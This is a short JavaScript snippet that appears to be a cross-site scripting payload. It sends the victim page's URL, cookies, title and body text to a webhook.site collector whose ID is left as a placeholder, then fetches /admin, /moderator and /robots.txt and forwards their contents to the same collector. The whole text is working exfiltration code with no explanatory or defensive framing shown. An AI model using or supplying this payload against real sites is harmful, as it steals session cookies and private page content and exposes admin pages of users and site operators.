const L = 'https://webhook.site/ВАШ-ID';
const send = (k, v) => fetch(L + '?' + k + '=' + encodeURIComponent(v), {mode: 'no-cors'});
send('loc', location.href);
send('cookie', document.cookie || '(none)');
send('title', document.title);
send('text', (document.body.innerText || '').slice(0, 1500));
for (const p of ['/admin', '/moderator', '/robots.txt']) {
  fetch(p).then(r => r.text()).then(t => send('p' + p.replace(/\W/g, '_'), t.slice(0, 500))).catch(() => {});
}